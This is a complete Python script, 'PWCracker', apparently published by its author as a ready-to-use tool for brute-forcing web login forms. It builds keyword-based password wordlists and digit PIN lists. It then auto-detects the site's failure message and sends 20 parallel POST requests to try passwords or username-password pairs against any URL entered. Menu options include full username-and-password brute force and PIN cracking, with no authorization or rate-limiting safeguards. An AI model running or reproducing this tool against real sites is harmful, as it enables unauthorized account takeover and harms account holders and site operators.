#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PWCracker v1.0.0 - Universal Web Password Cracker
Author: LeGee
GitHub: https://github.com/legee007
Telegram: https://t.me/legee7

A powerful multi-threaded web password cracking tool with intelligent wordlist generation.
"""

import itertools
import time
import requests
from html import escape as html_escape
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Event

VERSION = "1.0.0"

# ─── WORDLIST GENERATOR ───────────────────────────────────────────────────────
def generate_wordlist(keywords):
    words = set()
    nums = [k for k in keywords if k.isdigit()]
    strs = [k for k in keywords if not k.isdigit()]

    variants = set()
    for kw in keywords:
        variants.update([kw, kw.lower(), kw.upper(), kw.capitalize()])

    for a, b in itertools.permutations(variants, 2):
        for sep in ['', '_', '.', '-', '@', '!']:
            words.add(f"{a}{sep}{b}")

    for combo in itertools.permutations(variants, 3):
        for sep in ['', '_', '-']:
            words.add(sep.join(combo))

    for s in strs:
        for sv in [s, s.lower(), s.upper(), s.capitalize()]:
            for n in nums:
                words.add(f"{sv}{n}")
                words.add(f"{n}{sv}")
            for n1, n2 in itertools.permutations(nums, 2):
                words.add(f"{sv}{n1}{n2}")
                words.add(f"{n1}{sv}{n2}")
                words.add(f"{n1}{n2}{sv}")
            for n1, n2, n3 in itertools.permutations(nums, 3):
                words.add(f"{sv}{n1}{n2}{n3}")

    base = list(words)
    for w in base:
        for sp in ['!', '@', '#', '.', '_']:
            words.add(f"{w}{sp}")

    # interleave
    for s in strs:
        for sv in [s, s.lower(), s.upper(), s.capitalize()]:
            for n in nums:
                il = _interleave(sv, n)
                words.update(il)
                for w in il:
                    for sp in ['!', '@', '#', '.', '_']:
                        words.add(f"{w}{sp}")

    return [w for w in words if 4 <= len(w) <= 30]

def _interleave(s, n):
    results = set()
    total = len(s) + len(n)
    for positions in itertools.combinations(range(total), len(n)):
        pos_set = set(positions)
        res = []
        si = ni = 0
        for p in range(total):
            if p in pos_set:
                res.append(n[ni]); ni += 1
            else:
                res.append(s[si]); si += 1
        results.add(''.join(res))
    return results

def generate_digits(length, start=0):
    """Digit password generator"""
    total = 10 ** length
    return [str(i).zfill(length) for i in range(start, total)]

def detect_fail_text(url, data_sample):
    try:
        get_resp = requests.get(url, timeout=5).text
        post_resp = requests.post(url, data=data_sample, allow_redirects=True, timeout=5).text

        import re
        error_matches = re.findall(r'class=["\'].*?error.*?["\'][^>]*>([^<]+)<', post_resp)
        if error_matches:
            return [m.strip() for m in error_matches if m.strip()]

        get_words = set(re.findall(r'[\w]{4,}', get_resp))
        post_words = set(re.findall(r'[\w]{4,}', post_resp))
        new_words = post_words - get_words
        if new_words:
            return list(new_words)
    except:
        pass
    return None

# ─── MODE 1: PASSWORD ONLY (WORDLIST) ────────────────────────────────────────
def mode_password_wordlist():
    print("\n" + "=" * 50)
    print("  MODE: Password Only (Wordlist)")
    print("=" * 50)

    url = input("\n[?] URL: ").strip()
    if not url.startswith("http"):
        url = "http://" + url

    field = input("[?] Password field nomi (default: password): ").strip() or "password"

    print("[?] Keywords (vergul bilan):")
    raw = input(">>> ").strip()
    keywords = [k.strip() for k in raw.split(',') if k.strip()]

    if len(keywords) < 1:
        print("[-] Kamida 1 ta keyword kerak.")
        return

    print("\n[*] Xato matni aniqlanmoqda...")
    candidates = detect_fail_text(url, {field: 'PASSWORD'})
    fail_text = select_fail_text(candidates)

    print("\n[*] Wordlist yaratilmoqda...")
    wordlist = generate_wordlist(keywords)
    print(f"[+] {len(wordlist)} ta variant")

    crack_single_field(url, field, wordlist, fail_text)

# ─── MODE 2: FIXED USERNAME + PASSWORD (WORDLIST) ─────────────────────────────
def mode_fixed_username():
    print("\n" + "=" * 50)
    print("  MODE: Fixed Username + Password (Wordlist)")
    print("=" * 50)

    url = input("\n[?] URL: ").strip()
    if not url.startswith("http"):
        url = "http://" + url

    username_field = input("[?] Username field nomi (default: username): ").strip() or "username"
    password_field = input("[?] Password field nomi (default: password): ").strip() or "password"

    fixed_username = input("[?] Username: ").strip()

    print("[?] Password keywords (vergul bilan):")
    raw = input(">>> ").strip()
    keywords = [k.strip() for k in raw.split(',') if k.strip()]

    if not keywords:
        print("[-] Kamida 1 ta keyword kerak.")
        return

    print("\n[*] Xato matni aniqlanmoqda...")
    candidates = detect_fail_text(url, {username_field: fixed_username, password_field: 'PASSWORD'})
    fail_text = select_fail_text(candidates)

    print("\n[*] Wordlist yaratilmoqda...")
    passwords = generate_wordlist(keywords)
    print(f"[+] {len(passwords)} ta variant")

    crack_fixed_username(url, username_field, password_field, fixed_username, passwords, fail_text)

# ─── MODE 3: USERNAME + PASSWORD (BOTH WORDLIST) ──────────────────────────────
def mode_both_wordlist():
    print("\n" + "=" * 50)
    print("  MODE: Username + Password (Both Wordlist)")
    print("=" * 50)

    url = input("\n[?] URL: ").strip()
    if not url.startswith("http"):
        url = "http://" + url

    username_field = input("[?] Username field nomi (default: username): ").strip() or "username"
    password_field = input("[?] Password field nomi (default: password): ").strip() or "password"

    print("[?] Username keywords (vergul bilan):")
    raw_u = input(">>> ").strip()
    keywords_u = [k.strip() for k in raw_u.split(',') if k.strip()]

    print("[?] Password keywords (vergul bilan):")
    raw_p = input(">>> ").strip()
    keywords_p = [k.strip() for k in raw_p.split(',') if k.strip()]

    if not keywords_u or not keywords_p:
        print("[-] Har ikkalasi uchun kamida 1 ta keyword kerak.")
        return

    print("\n[*] Xato matni aniqlanmoqda...")
    candidates = detect_fail_text(url, {username_field: 'admin', password_field: 'PASSWORD'})
    fail_text = select_fail_text(candidates)

    print("\n[*] Username wordlist yaratilmoqda...")
    usernames = generate_wordlist(keywords_u)
    print(f"[+] {len(usernames)} ta username")

    print("[*] Password wordlist yaratilmoqda...")
    passwords = generate_wordlist(keywords_p)
    print(f"[+] {len(passwords)} ta password")

    crack_both(url, username_field, password_field, usernames, passwords, fail_text)

# ─── MODE 4: DIGIT PASSWORD ───────────────────────────────────────────────────
def mode_digit_password():
    print("\n" + "=" * 50)
    print("  MODE: Digit Password")
    print("=" * 50)

    url = input("\n[?] URL: ").strip()
    if not url.startswith("http"):
        url = "http://" + url

    field = input("[?] Password field nomi (default: password): ").strip() or "password"

    digits = input("[?] Necha xonali? (masalan 4, 5, 6): ").strip()
    digits = int(digits) if digits.isdigit() and 1 <= int(digits) <= 10 else 4

    total = 10 ** digits
    start = input(f"[?] Qaysi raqamdan boshlash? (default 0, max {total-1}): ").strip()
    start = int(start) if start.isdigit() else 0

    print("\n[*] Xato matni aniqlanmoqda...")
    candidates = detect_fail_text(url, {field: 'PASSWORD'})
    fail_text = select_fail_text(candidates)

    print(f"\n[*] {'0'*digits} dan {'9'*digits} gacha yaratilmoqda...")
    wordlist = generate_digits(digits, start)
    print(f"[+] {len(wordlist)} ta variant")

    crack_single_field(url, field, wordlist, fail_text)

# ─── HELPER: SELECT FAIL TEXT ─────────────────────────────────────────────────
def select_fail_text(candidates):
    if not candidates:
        return input("[?] Xato matnini qo'lda kiriting: ").strip()
    elif len(candidates) == 1:
        print(f"[+] Xato matni topildi: '{candidates[0]}'")
        return candidates[0]
    else:
        print("[?] Bir nechta variant topildi:")
        for i, c in enumerate(candidates, 1):
            print(f"    {i}. {c}")
        choice = input(">>> Raqam: ").strip()
        return candidates[int(choice) - 1] if choice.isdigit() and 1 <= int(choice) <= len(candidates) else candidates[0]

# ─── CRACK: SINGLE FIELD ──────────────────────────────────────────────────────
def crack_single_field(url, field, wordlist, fail_text):
    escaped = html_escape(fail_text)
    total = len(wordlist)
    found = [None]
    stop = Event()
    counter = [0]
    session = requests.Session()
    start = time.time()

    print(f"\n[*] Cracking boshlandi (20 thread). Jami: {total} ta\n")

    def try_pwd(pwd):
        if stop.is_set():
            return None
        try:
            resp = session.post(url, data={field: pwd}, allow_redirects=True, timeout=5)
            counter[0] += 1
            print(f"\r[*] ({counter[0]}/{total}): {pwd:<35}", end='', flush=True)
            if fail_text not in resp.text and escaped not in resp.text:
                return pwd
        except:
            pass
        return None

    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {ex.submit(try_pwd, pwd): pwd for pwd in wordlist}
        for future in as_completed(futures):
            result = future.result()
            if result:
                stop.set()
                elapsed = time.time() - start
                print(f"\n\n[+] PASSWORD TOPILDI: {result}")
                print(f"[+] Vaqt: {elapsed:.2f}s")
                found[0] = result
                break

    if not found[0]:
        elapsed = time.time() - start
        print(f"\n\n[-] Topilmadi. ({elapsed:.2f}s)")
    return found[0]

# ─── CRACK: FIXED USERNAME ────────────────────────────────────────────────────
def crack_fixed_username(url, username_field, password_field, username, passwords, fail_text):
    escaped = html_escape(fail_text)
    total = len(passwords)
    found = [None]
    stop = Event()
    counter = [0]
    session = requests.Session()
    start = time.time()

    print(f"\n[*] Cracking boshlandi (20 thread).")
    print(f"[*] Username: {username} | Passwords: {total}\n")

    def try_pwd(pwd):
        if stop.is_set():
            return None
        try:
            resp = session.post(url, data={username_field: username, password_field: pwd}, allow_redirects=True, timeout=5)
            counter[0] += 1
            print(f"\r[*] ({counter[0]}/{total}): {username:<20} : {pwd:<20}", end='', flush=True)
            if fail_text not in resp.text and escaped not in resp.text:
                return pwd
        except:
            pass
        return None

    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {ex.submit(try_pwd, pwd): pwd for pwd in passwords}
        for future in as_completed(futures):
            result = future.result()
            if result:
                stop.set()
                elapsed = time.time() - start
                print(f"\n\n[+] PASSWORD TOPILDI!")
                print(f"[+] Username: {username}")
                print(f"[+] Password: {result}")
                print(f"[+] Vaqt: {elapsed:.2f}s")
                found[0] = result
                break

    if not found[0]:
        elapsed = time.time() - start
        print(f"\n\n[-] Topilmadi. ({elapsed:.2f}s)")
    return found[0]

# ─── CRACK: BOTH USERNAME + PASSWORD ──────────────────────────────────────────
def crack_both(url, username_field, password_field, usernames, passwords, fail_text):
    escaped = html_escape(fail_text)
    total = len(usernames) * len(passwords)
    found = [None]
    stop = Event()
    counter = [0]
    session = requests.Session()
    start = time.time()

    print(f"\n[*] Cracking boshlandi (20 thread).")
    print(f"[*] Usernames: {len(usernames)} | Passwords: {len(passwords)} | Total: {total}\n")

    def try_login(username, password):
        if stop.is_set():
            return None
        try:
            resp = session.post(url, data={username_field: username, password_field: password}, allow_redirects=True, timeout=5)
            counter[0] += 1
            print(f"\r[*] ({counter[0]}/{total}): {username:<20} : {password:<20}", end='', flush=True)
            if fail_text not in resp.text and escaped not in resp.text:
                return (username, password)
        except:
            pass
        return None

    combinations = [(u, p) for u in usernames for p in passwords]

    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {ex.submit(try_login, u, p): (u, p) for u, p in combinations}
        for future in as_completed(futures):
            result = future.result()
            if result:
                stop.set()
                elapsed = time.time() - start
                print(f"\n\n[+] LOGIN TOPILDI!")
                print(f"[+] Username: {result[0]}")
                print(f"[+] Password: {result[1]}")
                print(f"[+] Vaqt: {elapsed:.2f}s")
                found[0] = result
                break

    if not found[0]:
        elapsed = time.time() - start
        print(f"\n\n[-] Topilmadi. ({elapsed:.2f}s)")
    return found[0]

def print_banner():
    banner = r"""
    ____  _       ______                __            
   / __ \| |     / / ____/________ ______/ /_____  _____
  / /_/ /| | /| / / /   / ___/ __ `/ ___/ //_/ _ \/ ___/
 / ____/ | |/ |/ / /___/ /  / /_/ / /__/ ,< /  __/ /    
/_/      |__/|__/\____/_/   \__,_/\___/_/|_|\___/_/     
                                                         
    """ + f"    v{VERSION} | Author: LeGee | github.com/legee007\n"
    print(banner)

# ─── MAIN MENU ────────────────────────────────────────────────────────────────
def main():
    print_banner()
    print("=" * 55)
    print("=" * 55)
    print("\n[?] Choose Attack Mode:\n")
    print("  [1] Password Only (Wordlist Attack)")
    print("  [2] Fixed Username + Password Bruteforce")
    print("  [3] Username + Password (Full Bruteforce)")
    print("  [4] Digit Password (PIN Crack)")
    print("\n  [0] Exit\n")
    print("=" * 55)

    choice = input("\n[>] Select: ").strip()

    if choice == '1':
        mode_password_wordlist()
    elif choice == '2':
        mode_fixed_username()
    elif choice == '3':
        mode_both_wordlist()
    elif choice == '4':
        mode_digit_password()
    elif choice == '0':
        print("\n[*] Exiting PWCracker. Stay safe!")
        exit()
    else:
        print("\n[-] Invalid choice. Try again.")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[!] Attack interrupted by user.")
    except Exception as e:
        print(f"\n[!] Error: {e}")
